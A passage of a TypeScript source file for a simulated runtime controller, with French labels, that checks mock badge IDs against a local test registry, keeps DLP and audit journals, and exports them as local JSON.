    this.state.dlpJournal = [incident, ...this.state.dlpJournal].slice(0, 150);
  }

  public verifyBadge(badgeIdInput: string): BadgeVerificationResult {
    const cleanId = badgeIdInput.trim().toUpperCase();
    const checkedAt = new Date().toISOString();
    const validSyntax = /^Z9-CERT-\d{4}-[A-Z0-9]{3,12}-\d{2}$/.test(cleanId);
    const record = LOCAL_TEST_BADGES[cleanId];
    const computedDigest = sha256Hex(`${cleanId}|${record?.secretSeed ?? 'UNKNOWN_LOCAL'}|Z-PUCE-V9-DLP-CLOCH`);

    let notExpired = false;
    let checksumMatch = false;
    let overallStatus: BadgeVerificationResult['overallStatus'] = 'INVALIDE';

    if (validSyntax && record) {
      notExpired = new Date(record.expiresAt).getTime() > Date.now();
      checksumMatch = true;
      if (record.revoked) {
        overallStatus = 'REVOQUE';
      } else if (!notExpired) {
        overallStatus = 'EXPIRE';
      } else {
        overallStatus = 'SIMULATION_VALIDE';
      }
    }

    const result: BadgeVerificationResult = {
      badgeId: cleanId || '(VIDE)',
      checkedAt,
      validSyntax,
      notExpired,
      checksumMatch,
      overallStatus,
      issuerNamespace: record?.namespace ?? 'INCONNU_HORS_REGISTRE_LOCAL',
      expiresAt: record?.expiresAt ?? 'N/A',
      roleClaim: record?.role ?? 'AUCUN',
      computedDigest,
      disclaimer: SIMULATION_DISCLAIMER,
    };

    this.state.lastBadgeResult = result;
    this.touchModule(
      'BADGE_VERIFY',
      overallStatus === 'SIMULATION_VALIDE' ? 'ACTIVE' : 'ALERT',
      `${result.badgeId} → ${overallStatus}`,
    );
    this.recordAudit(
      'BADGE_VERIFY',
      this.state.currentPhase,
      overallStatus === 'SIMULATION_VALIDE' ? 'PASS' : 'WARN',
      `Vérification badge simulée (${result.badgeId}) : ${overallStatus}. Simulation locale sans autorité de certification.`,
    );
    this.emit();
    return result;
  }

  public getPresetBadgeIds(): Array<{ id: string; label: string }> {
    return [
      { id: 'Z9-CERT-2026-ALPHA-01', label: 'Badge nominal (simulation valide)' },
      { id: 'Z9-CERT-2026-AUDIT-02', label: 'Badge auditeur DLP (simulation valide)' },
      { id: 'Z9-CERT-2024-EXP-03', label: 'Badge expiré (2024)' },
      { id: 'Z9-CERT-2025-REV-04', label: 'Badge révoqué' },
    ];
  }

  public buildExportPayload(): string {
    const snap = this.getSnapshot();
    const exportObj = {
      disclaimer: SIMULATION_DISCLAIMER,
      exportedAt: new Date().toISOString(),
      runtime: snap.runtimeName,
      modulePackage: snap.modulePackage,
      mode: snap.mode,
      networkPolicy: snap.networkPolicy,
      lifecycle: snap.lifecycle,
      cycleCount: snap.cycleCount,
      integrity: snap.integrity,
      modules: snap.modules,
      lastBadgeVerification: snap.lastBadgeResult,
      dlpJournal: snap.dlpJournal,
      memoryTrace: snap.memoryTrace,
      auditLog: snap.auditLog,
    };
    this.recordAudit('AUDIT_LOG', snap.currentPhase, 'INFO', `Export local du journal (${snap.auditLog.length} événements, ${snap.dlpJournal.length} entrées DLP)`);
    this.emit();
    return JSON.stringify(exportObj, null, 2);
  }
}

export const runtimeController = new AI23NRuntimeController();
